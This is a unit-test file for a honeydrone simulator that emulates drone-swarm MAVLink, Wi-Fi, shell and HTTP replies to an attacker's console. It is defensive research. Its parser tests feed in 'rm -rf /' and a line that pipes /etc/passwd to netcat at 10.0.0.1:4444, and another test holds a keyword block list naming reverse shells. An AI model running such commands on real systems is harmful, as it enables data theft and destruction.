import random
import unittest

from hdsim.console import Command, parse_command, render_response, extract_claims, wire_facts, surface_menu, SURFACES
from hdsim.observe import Defense, _Emitter
from hdsim.invariants import InvariantState
from hdsim.world import build_world
from hdsim.skills.catalog import load_attack_skills

SK = load_attack_skills()


class ParseTest(unittest.TestCase):
    def test_each_surface_has_a_verb_and_parses(self):
        for line, surface, verb in [
            ("wifi scan", "radio", "scan"),
            ("wifi join swarm-net key123", "radio", "join"),
            ("mav PARAM_REQUEST_LIST", "mavlink", "param_request_list"),
            ("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1", "mavlink", "command_long"),
            ("sh cat /etc/os-release", "shell", "cat"),
            ("http GET /status", "http", "get"),
        ]:
            c = parse_command(line)
            self.assertIsInstance(c, Command)
            self.assertEqual(c.surface, surface)
            self.assertEqual(c.verb, verb)

    def test_unknown_command_is_rejected_with_a_reason(self):
        c = parse_command("rm -rf /")
        self.assertFalse(c.ok)
        self.assertIn("unknown", c.error.lower())

    def test_mav_fields_become_a_mapping(self):
        c = parse_command("mav COMMAND_LONG command=MAV_CMD_DO_SET_MODE param1=4")
        self.assertEqual(c.verb, "command_long")
        self.assertEqual(c.fields["command"], "MAV_CMD_DO_SET_MODE")
        self.assertEqual(c.fields["param1"], "4")

    def test_a_command_carries_no_payload_grammar(self):
        # the grammar is a closed set of protocol verbs; there is no place to pass a shell pipeline
        c = parse_command("sh cat /etc/passwd | nc 10.0.0.1 4444")
        self.assertFalse(c.ok)


class RenderGenuineTest(unittest.TestCase):
    def setUp(self):
        self.w = build_world(6, 0.4, 3, SK)
        self.real = next(n for n in self.w.nodes if n.theta == "real" and n.role != "relay")
        self.gcs = next(n for n in self.w.nodes if n.theta == "gcs")

    def _em(self, node):
        return _Emitter(node, self.w, None, InvariantState(), random.Random(1), 120.0)

    def test_param_list_shows_firmware_and_is_deterministic(self):
        a = render_response(parse_command("mav PARAM_REQUEST_LIST"), self.real, self._em(self.real), self.w, random.Random(5))
        b = render_response(parse_command("mav PARAM_REQUEST_LIST"), self.real, self._em(self.real), self.w, random.Random(5))
        self.assertEqual(a, b)
        self.assertIn("PARAM_VALUE", a)

    def test_position_matches_the_emitter_track(self):
        txt = render_response(parse_command("mav REQUEST_DATA_STREAM"), self.real, self._em(self.real), self.w, random.Random(5))
        self.assertIn("GLOBAL_POSITION_INT", txt)

    def test_arm_on_a_real_drone_reports_a_result(self):
        txt = render_response(parse_command("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1"),
                              self.real, self._em(self.real), self.w, random.Random(5))
        self.assertIn("COMMAND_ACK", txt)

    def test_response_text_carries_no_ground_truth(self):
        for line in ("mav PARAM_REQUEST_LIST", "mav REQUEST_DATA_STREAM", "http GET /status", "sh cat /etc/os-release"):
            txt = render_response(parse_command(line), self.real, self._em(self.real), self.w, random.Random(5))
            for banned in ("theta", "honey", "real", "decoy", "fake"):
                self.assertNotIn(banned, txt.lower())


class ClaimsTest(unittest.TestCase):
    def test_arm_ack_supports_c2_control(self):
        txt = "COMMAND_ACK {command: MAV_CMD_COMPONENT_ARM_DISARM, result: MAV_RESULT_ACCEPTED}"
        kinds = extract_claims(parse_command("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1"), txt)
        self.assertIn("c2_control", kinds)

    def test_rejected_ack_supports_nothing(self):
        txt = "COMMAND_ACK {command: MAV_CMD_COMPONENT_ARM_DISARM, result: MAV_RESULT_DENIED}"
        kinds = extract_claims(parse_command("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1"), txt)
        self.assertNotIn("c2_control", kinds)

    def test_param_list_supports_params(self):
        kinds = extract_claims(parse_command("mav PARAM_REQUEST_LIST"), "PARAM_VALUE {id: SYSID_THISMAV, value: 2}")
        self.assertIn("params", kinds)


class SurfaceTableTest(unittest.TestCase):
    def test_every_surface_lists_its_verbs(self):
        self.assertEqual(set(SURFACES), {"radio", "mavlink", "shell", "http"})
        for s, spec in SURFACES.items():
            self.assertTrue(spec["verbs"])


class WireFactsTest(unittest.TestCase):
    def test_only_claims_within_the_cards_yields_are_kept(self):
        c = parse_command("mav PARAM_REQUEST_LIST")
        text = "PARAM_VALUE {id: SYSID_THISMAV, value: 2}"
        self.assertEqual([k for k, _, _ in wire_facts(c, text, {"params"})], ["params"])
        self.assertEqual(wire_facts(c, text, {"mission"}), [])

    def test_fact_value_is_the_response_line(self):
        c = parse_command("mav MISSION_REQUEST_LIST")
        fx = wire_facts(c, "MISSION_COUNT {count: 4, mission: M-12, current: 1}", {"mission"})
        self.assertEqual(len(fx), 1)
        self.assertIn("MISSION_COUNT", fx[0][2])

    def test_menu_lists_four_surfaces_and_no_payloads(self):
        m = surface_menu()
        for s in ("radio", "mavlink", "shell", "http"):
            self.assertIn(s, m)
        for banned in ("exploit", "payload", "reverse shell", "nc "):
            self.assertNotIn(banned, m.lower())


class ReconClaimsTest(unittest.TestCase):
    def test_scan_reveals_presence_kinds(self):
        k = extract_claims(parse_command("wifi scan"), "BSS {ssid: m-mesh, signal: -60, enc: WPA2}")
        for kind in ("wifi_access", "rf_presence", "drone_located"):
            self.assertIn(kind, k)

    def test_heartbeat_reveals_the_mavlink_endpoint(self):
        k = extract_claims(parse_command("mav HEARTBEAT"), "HEARTBEAT {type: QUADROTOR, sysid: 2}")
        self.assertIn("mavlink_endpoint", k)

    def test_status_page_reveals_the_companion(self):
        k = extract_claims(parse_command("http GET /status"), "200 OK {firmware: 4.4.4, uptime: 3600}")
        self.assertIn("companion_found", k)


class ControlAcceptanceTest(unittest.TestCase):
    def _arm(self, node, defense):
        w = build_world(6, 0.4, 3, SK)
        em = _Emitter(node, w, defense, InvariantState(), random.Random(0), 100.0)
        outs = [render_response(parse_command("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1"),
                                node, em, w, random.Random(i)) for i in range(40)]
        return sum("ACCEPTED" in o for o in outs)

    def test_emulated_acceptance_is_the_same_for_every_flight_controller(self):
        """Review C4: the emulator never makes a honeydrone easier to take over than a genuine drone.
        The consequence group only decides whether an accepted command visibly changes the track."""
        w = build_world(6, 0.4, 3, SK)
        honey = next(n for n in w.nodes if n.theta == "honey")
        real = next(n for n in w.nodes if n.theta == "real")
        from hdsim.observe import Story
        st = Story(slot=0, mission_id=w.swarm.mission_id, firmware=w.swarm.firmware, airframe=w.swarm.airframe)
        rate = lambda node, d: sum(self._arm1(node, d, i) for i in range(50)) / 50
        rates = {rate(node, d) for node, d in ((honey, Defense("S5", frozenset({"consequence"}), story=st)),
                                              (honey, Defense("S2", frozenset(), story=st)), (real, None))}
        self.assertEqual(rates, {1.0})          # open link (default): every valid command lands, on any drone

    def _arm1(self, node, defense, i):
        w = build_world(6, 0.4, 3, SK)
        em = _Emitter(node, w, defense, InvariantState(), random.Random(0), 100.0)
        return "ACCEPTED" in render_response(parse_command("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1"),
                                             node, em, w, random.Random(i))

    def test_an_accepted_control_reply_marks_the_drone_as_commanded(self):
        from hdsim.console import marks_injection
        arm = parse_command("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1")
        self.assertTrue(marks_injection(arm, "COMMAND_ACK {command: MAV_CMD_COMPONENT_ARM_DISARM, result: MAV_RESULT_ACCEPTED}"))
        self.assertFalse(marks_injection(arm, "COMMAND_ACK {command: MAV_CMD_COMPONENT_ARM_DISARM, result: MAV_RESULT_FAILED}"))
        self.assertFalse(marks_injection(parse_command("mav HEARTBEAT"), "MAV_RESULT_ACCEPTED"))


class GroundStationCoherenceTest(unittest.TestCase):
    def setUp(self):
        self.w = build_world(6, 0.4, 3, SK)
        self.gcs = next(n for n in self.w.nodes if n.theta == "gcs")

    def _em(self):
        return _Emitter(self.gcs, self.w, None, InvariantState(), random.Random(1), 120.0)

    def test_gcs_heartbeat_identifies_as_a_ground_station(self):
        txt = render_response(parse_command("mav HEARTBEAT"), self.gcs, self._em(), self.w, random.Random(5))
        self.assertIn("GCS", txt)
        self.assertNotIn("QUADROTOR", txt)

    def test_arming_a_ground_station_is_always_refused(self):
        outs = [render_response(parse_command("mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1"),
                                self.gcs, self._em(), self.w, random.Random(i)) for i in range(40)]
        self.assertTrue(all("MAV_RESULT_FAILED" in o for o in outs))


class MavlinkFidelityTest(unittest.TestCase):
    def test_global_position_is_in_degrees_times_1e7(self):
        w = build_world(6, 0.4, 3, SK)
        real = next(n for n in w.nodes if n.theta == "real" and n.role != "relay")
        em = _Emitter(real, w, None, InvariantState(), random.Random(1), 300.0)
        txt = render_response(parse_command("mav REQUEST_DATA_STREAM"), real, em, w, random.Random(5))
        import re
        m = re.search(r"lat: (-?\d+)", txt)
        self.assertIsNotNone(m)
        self.assertGreater(abs(int(m.group(1))), 1_000_000)      # degE7, not a raw metre value


class WellFormedTest(unittest.TestCase):
    def test_expected_message_must_be_present_for_the_command(self):
        from hdsim.console import response_wellformed
        self.assertTrue(response_wellformed(parse_command("mav REQUEST_DATA_STREAM"),
                                            "GLOBAL_POSITION_INT {lat: 375000000, lon: 1269000000}"))
        # an invented, non-MAVLink message is not a well-formed answer to this command
        self.assertFalse(response_wellformed(parse_command("mav REQUEST_DATA_STREAM"),
                                             "CROSS_NODE {node_id: 2, status: active}"))

    def test_param_list_needs_param_value(self):
        from hdsim.console import response_wellformed
        self.assertTrue(response_wellformed(parse_command("mav PARAM_REQUEST_LIST"), "PARAM_VALUE {id: X, value: 1}"))
        self.assertFalse(response_wellformed(parse_command("mav PARAM_REQUEST_LIST"), '{"params": {}}'))

    def test_json_dump_is_not_well_formed(self):
        from hdsim.console import response_wellformed
        self.assertFalse(response_wellformed(parse_command("mav HEARTBEAT"), '{"HEARTBEAT": {"type": "QUADROTOR"}}'))


class RoleCueTest(unittest.TestCase):
    """Roles leave traces on the wire: who a node talks to, how much of the mission it holds, its clock."""

    def setUp(self):
        self.w = build_world(10, 0.3, 4, SK)
        self.by = {n.role: n for n in self.w.nodes if n.theta in ("real", "gcs")}

    def _say(self, node, line, defense=None, t=300.0):
        em = _Emitter(node, self.w, defense, InvariantState(), random.Random(2), t)
        return render_response(parse_command(line), node, em, self.w, random.Random(2))

    def test_sniff_shows_command_peers_by_role(self):
        leader = self._say(self.by["leader"], "wifi sniff swarm-mesh")
        follower = self._say(self.by["follower"], "wifi sniff swarm-mesh")
        self.assertIn("from: [255", leader)                   # the leader hears the ground station
        self.assertIn("COMMAND_LONG", leader)                  # and sends commands on
        self.assertNotIn("from: [255", follower)              # a follower only hears its leader or relay
        self.assertTrue(follower.startswith("TRAFFIC {"))

    def test_mission_scope_full_only_on_leader_and_ground_station(self):
        legs = self.w.swarm.n_legs
        self.assertIn(f"count: {legs}", self._say(self.by["leader"], "mav MISSION_REQUEST_LIST"))
        self.assertIn(f"count: {legs}", self._say(self.by["gcs"], "mav MISSION_REQUEST_LIST"))
        self.assertIn("count: 1,", self._say(self.by["follower"], "mav MISSION_REQUEST_LIST"))

    def test_system_time_follows_sim_clock(self):
        from hdsim.console import SIM_EPOCH_US
        a = self._say(self.by["follower"], "mav SYSTEM_TIME", t=100.0)
        b = self._say(self.by["follower"], "mav SYSTEM_TIME", t=160.0)
        ua = int(a.split("time_unix_usec: ")[1].split(",")[0]); ub = int(b.split("time_unix_usec: ")[1].split(",")[0])
        self.assertEqual(ub - ua, 60_000_000)
        self.assertEqual(ua, SIM_EPOCH_US + 100_000_000)
        boot = int(a.split("time_boot_ms: ")[1].split("}")[0])
        self.assertGreater(boot, 100_000)                       # booted before take-off

    def test_standby_leader_honeydrone_keeping_cross_node_looks_like_a_spare(self):
        from hdsim.observe import Story
        w = build_world(10, 0.3, 4, SK, honey_roles=("standby_leader",))
        h = next(n for n in w.nodes if n.theta == "honey")
        st = Story(slot=9, mission_id=w.swarm.mission_id, firmware=w.swarm.firmware, airframe=w.swarm.airframe,
                   role="standby_leader")
        keep = Defense("S1", frozenset({"cross_node", "timing", "physics", "cross_channel"}), story=st)
        bare = Defense("S1", frozenset(), story=st)
        em = lambda d: _Emitter(h, w, d, InvariantState(), random.Random(2), 300.0)
        say = lambda d, line: render_response(parse_command(line), h, em(d), w, random.Random(2))
        self.assertIn("from: [255", say(keep, "wifi sniff swarm-mesh"))
        self.assertIn(f"count: {w.swarm.n_legs}", say(keep, "mav MISSION_REQUEST_LIST"))
        self.assertIn("from: []", say(bare, "wifi sniff swarm-mesh"))      # no swarm traffic reaches it
        self.assertNotIn("time_unix_usec: 1797", say(bare, "mav SYSTEM_TIME").replace(" ", " "))


class RelayHoneydroneWireTest(unittest.TestCase):
    def test_follower_behind_a_relay_honeydrone_names_it_and_the_relay_lists_it(self):
        from hdsim.observe import Story
        w = build_world(10, 0.3, 1, SK)
        h = next(n for n in w.nodes if n.theta == "honey" and n.role == "relay")
        f = next(n for n in w.nodes if n.relay_via == h.id)
        st = Story(slot=h.slot, mission_id=w.swarm.mission_id, firmware=w.swarm.firmware,
                   airframe=w.swarm.airframe, role="relay")
        keep = Defense("S1", frozenset({"cross_node", "timing", "physics"}), story=st)
        say = lambda node, d: render_response(parse_command("wifi sniff swarm-mesh"), node,
                                              _Emitter(node, w, d, InvariantState(), random.Random(2), 300.0),
                                              w, random.Random(2))
        self.assertIn(f"from: [{h.slot + 1}]", say(f, None))
        self.assertIn(str(f.slot + 1), say(h, keep).split("to:")[1])


class GenuineVariationTest(unittest.TestCase):
    """Review C3/H1: genuine drones are not clones of one another, and a stock decoy image's timing is
    different from the swarm's without being trivially separable."""

    def _sh(self, node, w, d=None, line="sh ps"):
        inv = InvariantState()
        inv.session = True                       # logged in: the shell answers
        em = _Emitter(node, w, d, inv, random.Random(3), 400.0)
        return render_response(parse_command(line), node, em, w, random.Random(3))

    def test_genuine_drones_differ_and_each_is_stable(self):
        w = build_world(10, 0.3, 2, SK)
        a, b = [n for n in w.nodes if n.theta == "real"][:2]
        self.assertNotEqual(self._sh(a, w), self._sh(b, w))
        self.assertEqual(self._sh(a, w), self._sh(a, w))
        self.assertNotEqual(self._sh(a, w, line="sh ls"), self._sh(b, w, line="sh ls"))

    def test_stock_images_are_clones(self):
        from hdsim.observe import Story
        w = build_world(10, 0.3, 2, SK)
        h1, h2 = [n for n in w.nodes if n.theta == "honey"][:2]
        st = Story(slot=7, mission_id="M-1", firmware="4.4.4", airframe="quad")
        bare = Defense("S2", frozenset(), story=st)
        self.assertEqual(self._sh(h1, w, bare), self._sh(h2, w, bare))

    def test_stock_timing_overlaps_genuine(self):
        from hdsim.observe import Story
        w = build_world(10, 0.3, 2, SK)
        real = next(n for n in w.nodes if n.theta == "real")
        h = next(n for n in w.nodes if n.theta == "honey")
        st = Story(slot=7, mission_id="M-1", firmware="4.4.4", airframe="quad")
        rd = sorted(x for i in range(200) for x in _Emitter(real, w, None, InvariantState(), random.Random(i), 1.0).delays())
        hd = [x for i in range(200) for x in _Emitter(h, w, Defense("S2", frozenset(), story=st), InvariantState(), random.Random(i), 1.0).delays()]
        lo, hi = rd[len(rd) // 10], rd[9 * len(rd) // 10]
        inside = sum(lo <= x <= hi for x in hd) / len(hd)
        self.assertTrue(0.2 < inside < 0.95, inside)


class FlightOpsTest(unittest.TestCase):
    """Drone operations realism: a flying drone's battery drains with flight time and its GPS shows a
    varying satellite count; a stock decoy image that does not keep physics sits on a bench at 100%."""

    def _stream(self, node, w, d, t):
        em = _Emitter(node, w, d, InvariantState(), random.Random(int(t)), t)
        return render_response(parse_command("mav REQUEST_DATA_STREAM"), node, em, w, random.Random(int(t)))

    def _batt(self, text):
        return int(text.split("battery_remaining: ")[1].split(",")[0].split("}")[0])

    def test_genuine_battery_drains_and_gps_varies(self):
        w = build_world(8, 0.35, 1, SK)
        real = next(n for n in w.nodes if n.theta == "real")
        a, b = self._stream(real, w, None, 60.0), self._stream(real, w, None, 900.0)
        self.assertIn("GPS_RAW_INT {", a)
        self.assertGreater(self._batt(a), self._batt(b))
        self.assertTrue(40 <= self._batt(b) <= 95)
        sats = {self._stream(real, w, None, float(t)).split("satellites_visible: ")[1].split(",")[0] for t in range(0, 600, 30)}
        self.assertGreater(len(sats), 1)

    def test_stock_image_battery_does_not_drain(self):
        from hdsim.observe import Story
        w = build_world(8, 0.35, 1, SK)
        h = next(n for n in w.nodes if n.theta == "honey")
        st = Story(slot=7, mission_id="M-1", firmware="4.4.4", airframe="quad")
        bare = Defense("S2", frozenset(), story=st)
        keep = Defense("S1", frozenset({"physics"}), story=st)
        self.assertEqual(self._batt(self._stream(h, w, bare, 60.0)), self._batt(self._stream(h, w, bare, 900.0)))
        self.assertGreater(self._batt(self._stream(h, w, keep, 60.0)), self._batt(self._stream(h, w, keep, 900.0)))


class StrictFormTest(unittest.TestCase):
    """Round-2 I/O review: a reply mixing a protocol line with stray text passed; invented fields passed."""

    def test_every_line_must_be_a_protocol_message(self):
        from hdsim.console import response_wellformed
        c = parse_command("wifi scan")
        self.assertTrue(response_wellformed(c, "BSS {ssid: m-1-mesh, signal: -60, enc: WPA2}"))
        self.assertFalse(response_wellformed(c, 'BSS {ssid: m-1-mesh, signal: -60}\n", "note": "scan done"}'))

    def test_reply_must_carry_the_fields_of_the_message(self):
        from hdsim.console import missing_fields
        ref = "TRAFFIC {frames: 12, proto: mavlink, from: [1], to: [1]}\nMSGS {sent: [HEARTBEAT]}"
        self.assertEqual(missing_fields("TRAFFIC {bssid: 1, channel: 6, type: 8}", ref),
                         ["frames", "from", "proto", "to"])
        self.assertEqual(missing_fields("TRAFFIC {frames: 3, proto: mavlink, from: [2], to: [2]}", ref), [])


class TrafficCountTest(unittest.TestCase):
    def test_genuine_sniff_frame_count_varies_between_captures(self):
        """Found by the consistency audit (12/16): a genuine drone answered every sniff with the same frame
        count, a frozen reply no real capture gives; the honeydrone was then judged against that."""
        import re
        from hdsim.observe import _Emitter
        from hdsim.invariants import InvariantState
        w = build_world(8, 0.3, 4, SK)
        real = next(n for n in w.nodes if n.theta == "real")
        frames = {re.search(r"frames: (\d+)", render_response(parse_command("wifi sniff m"), real,
                  _Emitter(real, w, None, InvariantState(), random.Random(i), 100.0 + i), w, random.Random(i))).group(1)
                  for i in range(8)}
        self.assertGreater(len(frames), 2)


class MessageFieldsTest(unittest.TestCase):
    def test_field_names_of_reference_reply(self):
        from hdsim.console import message_fields, missing_fields
        ref = "BSS {ssid: SWARM, signal: -60, enc: WPA2}"
        self.assertEqual(message_fields(ref), {"BSS": ["enc", "signal", "ssid"]})
        self.assertEqual(missing_fields("BSS {ssid: X}", ref), ["enc", "signal"])
        self.assertEqual(message_fields("plain text"), {})
class EncoderTest(unittest.TestCase):
    """Review C3/C5: the protocol layer is an encoder. MAVLink fixes each message's field set, order and
    types, so the model's field order, extra fields and number formats must not reach the wire."""
    REF = "GLOBAL_POSITION_INT {lat: 375000000, lon: 1269000000, hdg: 1200, alt: 50000, relative_alt: 50000}\nSYS_STATUS {mode: auto, load: 420}"

    def test_fields_follow_the_message_definition(self):
        from hdsim.console import render_messages
        out = render_messages([{"name": "GLOBAL_POSITION_INT",
                                "fields": {"alt": 50000.0, "lat": 375000001, "extra": 1, "lon": 1269000000,
                                           "hdg": 1200, "relative_alt": "50000"}}], self.REF)
        self.assertEqual(out, "GLOBAL_POSITION_INT {lat: 375000001, lon: 1269000000, hdg: 1200, alt: 50000, relative_alt: 50000}")

    def test_messages_the_command_does_not_produce_are_not_sent(self):
        from hdsim.console import render_messages
        self.assertEqual(render_messages([{"name": "CROSS_NODE", "fields": {"a": 1}}], self.REF), "")

    def test_expected_reply_names_messages_and_fields_but_no_values(self):
        from hdsim.console import expected_reply
        e = expected_reply(parse_command("mav REQUEST_DATA_STREAM"), self.REF)
        self.assertIn("GLOBAL_POSITION_INT {lat, lon, hdg, alt, relative_alt}", e)
        self.assertIn("SYS_STATUS {mode, load}", e)
        self.assertNotIn("375000000", e)

    def test_every_message_and_field_is_checked(self):
        from hdsim.console import missing_fields, missing_messages
        txt = "GLOBAL_POSITION_INT {lat: 1, lon: 2, hdg: 3, alt: 4, relative_alt: 5}"
        self.assertEqual(missing_messages(txt, self.REF), ["SYS_STATUS"])
        self.assertEqual(missing_fields(txt + "\nSYS_STATUS {mode: auto}", self.REF), ["load"])

    def test_command_result_must_match_the_drone(self):
        from hdsim.console import state_mismatch
        ref = "COMMAND_ACK {command: MAV_CMD_COMPONENT_ARM_DISARM, result: MAV_RESULT_FAILED}"
        self.assertIn("result", state_mismatch(ref.replace("FAILED", "ACCEPTED"), ref))

    def test_status_mode_and_heading_must_match_the_drone(self):
        """smoke_twin9: honeydrones said system_status BOOT in flight, SYS_STATUS mode AUTO while their own
        COMMAND_ACK said LAND, and VFR_HUD heading in centidegrees (100x); the body answers otherwise."""
        from hdsim.console import state_mismatch
        ref = ("HEARTBEAT {type: HEXAROTOR, autopilot: ARDUPILOTMEGA, system_status: ACTIVE, sysid: 3}\n"
               "SYS_STATUS {mode: LAND, load: 0}\nVFR_HUD {airspeed: 8.0, heading: 291}")
        self.assertIn("system_status", state_mismatch(ref.replace("ACTIVE", "BOOT"), ref))
        self.assertIn("mode", state_mismatch(ref.replace("mode: LAND", "mode: AUTO"), ref))
        self.assertIn("heading", state_mismatch(ref.replace("heading: 291", "heading: 29100"), ref))
        self.assertIn("load", state_mismatch(ref.replace("load: 0", "load: 350"), ref))
        self.assertEqual(state_mismatch(ref, ref), "")


class AirframeTypeTest(unittest.TestCase):
    """r6: the emulator sent HEARTBEAT type QUADROTOR from every airframe, so a hexa swarm's genuine drones
    contradicted their own AUTOPILOT_VERSION board. MAV_TYPE follows the airframe."""

    def test_heartbeat_type_follows_the_airframe(self):
        from hdsim.console import mav_type
        self.assertEqual(mav_type("hexa"), "HEXAROTOR")
        self.assertEqual(mav_type("octo"), "OCTOROTOR")
        self.assertEqual(mav_type("quad-x"), "QUADROTOR")
        self.assertEqual(mav_type("quad"), "QUADROTOR")

    def test_genuine_drone_heartbeat_matches_the_swarm_airframe(self):
        from hdsim.console import mav_type
        for seed in range(8):
            w = build_world(6, 0.4, seed, SK)
            d = next(n for n in w.nodes if n.theta == "real" and n.role not in ("gcs", "decoy_gcs"))
            em = _Emitter(d, w, None, InvariantState(), random.Random(1), 50.0)
            txt = render_response(parse_command("mav HEARTBEAT"), d, em, w, random.Random(1))
            self.assertIn(f"type: {mav_type(w.swarm.airframe)}", txt)


class CompromiseRuleTest(unittest.TestCase):
    """r7: two genuine-drone compromises were counted without a real takeover. (1) A shell command answered
    `uid=...` with no session, which counted as a companion shell; (2) DO_SET_MODE with a mode the firmware
    does not have was ACCEPTED (mode UNKNOWN), which counted as C2 control."""

    def setUp(self):
        self.w = build_world(8, 0.35, 2, SK)
        self.d = next(n for n in self.w.nodes if n.theta == "real" and n.role == "follower")

    def _say(self, cmd, inv, seed=1):
        em = _Emitter(self.d, self.w, None, inv, random.Random(seed), 100.0)
        return render_response(parse_command(cmd), self.d, em, self.w, random.Random(seed))

    def test_shell_needs_a_session(self):
        txt = self._say("sh id", InvariantState())
        self.assertNotIn("uid=", txt)
        self.assertEqual(extract_claims(parse_command("sh id"), txt), [])

    def test_shell_answers_after_a_login(self):
        inv = InvariantState()
        inv.session = True
        self.assertIn("uid=", self._say("sh id", inv))

    def test_login_opens_a_session(self):
        from hdsim.console import marks_session
        self.assertTrue(marks_session(parse_command("http POST /login a b"), "200 OK {token: session-granted}"))
        self.assertFalse(marks_session(parse_command("http POST /login a b"), "401 Unauthorized"))

    def test_unknown_mode_is_never_accepted(self):
        for s in range(80):
            txt = self._say("mav COMMAND_LONG command=MAV_CMD_DO_SET_MODE param1=99", InvariantState(), s)
            self.assertNotIn("MAV_RESULT_ACCEPTED", txt)


class CredentialAcceptanceTest(unittest.TestCase):
    """민성 12/17: no acceptance percentage. A flight controller decides from its own state: the swarm signs its
    control link, so a control command lands only with a key the swarm issued (a key taken from a genuine
    member works; a honeydrone's key does not work on a genuine drone), and only if the command is valid
    for the drone (a mode it has). `link_auth: open` is the unsigned default of the firmware: every valid
    command lands."""

    ARM = "mav COMMAND_LONG command=MAV_CMD_COMPONENT_ARM_DISARM param1=1"
    MODE = "mav COMMAND_LONG command=MAV_CMD_DO_SET_MODE param1=9"

    def setUp(self):
        import hdsim.console as C
        self.C = C
        self.old = C.LINK_AUTH
        C.LINK_AUTH = "signed"
        self.w = build_world(8, 0.35, 2, SK)
        self.real = [n for n in self.w.nodes if n.theta == "real" and n.role not in ("gcs", "decoy_gcs")]
        self.honey = next(n for n in self.w.nodes if n.theta == "honey")
        self.d = self.real[0]

    def tearDown(self):
        self.C.LINK_AUTH = self.old

    def _say(self, cmd, node=None, defense=None):
        node = node or self.d
        out = set()
        for s in range(30):                     # no randomness left: every seed gives the same answer
            em = _Emitter(node, self.w, defense, InvariantState(), random.Random(s), 100.0)
            out.add(render_response(parse_command(cmd), node, em, self.w, random.Random(s)))
        self.assertEqual(len(out), 1)
        return out.pop()

    def test_unsigned_command_is_refused(self):
        self.assertIn("MAV_RESULT_DENIED", self._say(self.MODE))
        self.assertIn("MAV_RESULT_FAILED", self._say(self.ARM))

    def test_key_from_a_genuine_member_lands(self):
        tok = self.w.ledger.issue("wifi_psk", self.real[1].id)
        self.assertIn("MAV_RESULT_ACCEPTED", self._say(f"{self.MODE} key={tok}"))
        self.assertIn("MAV_RESULT_ACCEPTED", self._say(f"{self.ARM} key={tok}"))

    def test_honeydrone_key_does_not_work_on_a_genuine_drone(self):
        tok = self.w.ledger.issue("wifi_psk", self.honey.id)
        self.assertIn("MAV_RESULT_DENIED", self._say(f"{self.MODE} key={tok}"))

    def test_unknown_mode_fails_even_with_a_key(self):
        tok = self.w.ledger.issue("wifi_psk", self.real[1].id)
        self.assertIn("MAV_RESULT_FAILED", self._say(f"mav COMMAND_LONG command=MAV_CMD_DO_SET_MODE param1=99 key={tok}"))

    def test_open_link_accepts_every_valid_command(self):
        self.C.LINK_AUTH = "open"
        self.assertIn("MAV_RESULT_ACCEPTED", self._say(self.MODE))

    def test_no_acceptance_probability_is_left(self):
        self.assertFalse(hasattr(self.C, "ACCEPT_P"))


class HardeningTest(unittest.TestCase):
    """cfg harden_on_contact (r12 cell e4): once the defence sees its first command on a honeydrone, the swarm's
    control links are signed from that moment (console.SIGNED_FROM). Before it every valid command lands (the
    firmware's unsigned default); after it a genuine drone takes only a key the swarm issued, and a honeydrone
    takes the backup station's key its lures carry."""
    MODE = "mav COMMAND_LONG command=MAV_CMD_DO_SET_MODE param1=9"

    def setUp(self):
        import hdsim.console as C
        self.C = C
        self.old = (C.LINK_AUTH, C.SIGNED_FROM)
        C.LINK_AUTH, C.SIGNED_FROM = "open", 150.0
        self.w = build_world(8, 0.35, 2, SK)
        self.d = next(n for n in self.w.nodes if n.theta == "real" and n.role not in ("gcs", "decoy_gcs"))
        self.honey = next(n for n in self.w.nodes if n.theta == "honey")

    def tearDown(self):
        self.C.LINK_AUTH, self.C.SIGNED_FROM = self.old

    def _say(self, cmd, node, t, defense=None):
        em = _Emitter(node, self.w, defense, InvariantState(), random.Random(0), t)
        return render_response(parse_command(cmd), node, em, self.w, random.Random(0))

    def test_open_before_the_first_contact(self):
        self.assertIn("MAV_RESULT_ACCEPTED", self._say(self.MODE, self.d, 100.0))

    def test_signed_after_it(self):
        self.assertIn("MAV_RESULT_DENIED", self._say(self.MODE, self.d, 200.0))

    def test_backup_station_key_works_on_a_honeydrone_only(self):
        from hdsim.observe import Defense
        if not self.w.assets:
            self.skipTest("world has no backup station")
        tok = self.w.ledger.issue("wifi_psk", self.w.assets[0].id)
        self.assertIn("MAV_RESULT_DENIED", self._say(f"{self.MODE} key={tok}", self.d, 200.0))
        dfn = Defense("S1", frozenset(), pool=frozenset({tok}))
        self.assertIn("MAV_RESULT_ACCEPTED", self._say(f"{self.MODE} key={tok}", self.honey, 200.0, dfn))


class HardeningContactTest(unittest.TestCase):
    def test_only_a_command_to_the_honeydrone_itself_is_contact(self):
        """smoke_twin10b/emu8: a 'wifi scan' addressed to a honeydrone hardened the links, but a scan measures the
        air, not the drone. Contact = a MAVLink, shell or HTTP command the honeydrone itself received."""
        from hdsim.console import is_contact
        self.assertFalse(is_contact(parse_command("wifi scan")))
        self.assertFalse(is_contact(parse_command("wifi sniff swarm-mesh")))
        self.assertTrue(is_contact(parse_command("mav HEARTBEAT")))
        self.assertTrue(is_contact(parse_command("sh id")))
        self.assertTrue(is_contact(parse_command("http GET /status")))
